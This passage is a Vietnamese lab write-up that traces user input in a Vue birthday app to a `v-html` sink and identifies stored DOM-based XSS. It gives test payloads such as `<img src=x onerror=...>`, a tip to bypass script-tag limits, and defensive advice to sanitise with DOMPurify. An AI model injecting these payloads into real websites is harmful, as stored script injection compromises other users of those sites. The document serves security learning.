Sink ở đây là **`v-html`** — cơ chế bắt trình duyệt diễn giải chuỗi thành HTML (`innerHTML`). Đối chiếu với cột ngày `{{ bday.bdate }}`: **nội suy text (`{{ }}`) được Vue tự escape**, nên `bdate` an toàn, chỉ **`person`** là đường vào.

Lần theo dữ liệu từ input tới sink — **không có bước làm sạch HTML nào ở frontend**:

| Giai đoạn | Code trong component |
|---|---|
| Nhập tên | `v-model="addBdayForm.person"` |
| Tạo payload | `person: this.addBdayForm.person` |
| Gửi lên API | `axios.post(path, payload)` |
| Đọc lại danh sách | `this.bdays = res.data.bdays` |
| Render tên thành HTML (sink) | `v-html=bday.person` |

Chức năng **Update** cũng đẩy `editBdayForm.person` lên API rồi tải lại danh sách — **cùng đường**.

**Phân biệt rạch ròi:**
- **Source** (dữ liệu vào frontend): `res.data.bdays` từ API; `person` bắt nguồn từ form người dùng.
- **Dữ liệu truyền đi:** `bday.person`.
- **Sink:** `v-html` → `innerHTML`.

Vì dữ liệu được **lưu ở server** rồi trả về nguyên dạng, còn điểm chèn nguy hiểm nằm trong **JS phía trình duyệt** → giả thuyết là **stored DOM-based XSS**. *(Chưa có code backend nên chưa chắc API có lọc không — phải kiểm chứng trên lab.)*

### 3. Kiểm chứng theo thang (từ nhẹ đến nặng)

Làm từng nấc để biết chính xác dừng ở đâu nếu bị chặn:

1. **HTML injection trước.** Add Bday → Person: `<b>DOMTEST123</b>`. Nếu tên hiện **in đậm** và trong Elements có thẻ `<b>` → xác nhận HTML được chèn (không bị escape).
2. **Thực thi JavaScript.** Tiếp theo: `<img src=x onerror="alert('DOM-XSS')">`. Hộp thoại nổ → xác nhận XSS *(nhớ: `<script>` không chạy qua `innerHTML`, nên dùng `onerror`)*.
3. **Tính lưu trữ.** Reload trang: nếu payload **vẫn chạy sau khi tải lại** → **stored** (dữ liệu nằm ở server, không phải chỉ trong DOM phiên hiện tại).
4. **Nếu không nổ:** xem response `GET /bdays` (payload có bị backend lọc khi lưu không), xem DOM trong Elements và lỗi Console (bị CSP/chính sách trình duyệt chặn hay bị sanitize).

---

### Những điều học được

- **Quy trình săn DOM-based XSS trong SPA:** liệt kê source trong DevTools → `Ctrl+Shift+F` tìm sink nguy hiểm (`v-html`, `innerHTML`, `eval`, `document.write`) → lần theo luồng dữ liệu từ input tới sink → kiểm chứng theo thang.
- **`?raw` của Vite:** lấy được source gốc chưa biên dịch; **source map** giúp ánh xạ bản compiled ↔ bản nguồn.
- **Vue: `{{ }}` an toàn, `v-html` nguy hiểm.** Text interpolation được escape tự động; `v-html` chèn thẳng HTML (`innerHTML`) → chỉ dùng cho nội dung tin cậy, và nên sanitise (vd DOMPurify) nếu dữ liệu đến từ người dùng.
- **Dấu hiệu stored DOM-based XSS:** payload được server lưu lại và trả nguyên dạng, nhưng điểm render nguy hiểm nằm ở JS phía client (sink trong DOM), không phải trong HTML response từ server.
- **`<script>` không chạy qua `innerHTML`/`v-html`** → dùng payload có event handler như `<img src=x onerror=...>` hoặc `<svg onload=...>`.
- **Kiểm chứng theo thang** (HTML injection → thực thi JS → kiểm tra lưu trữ) giúp xác định chính xác bị chặn ở lớp nào (frontend, backend, hay CSP).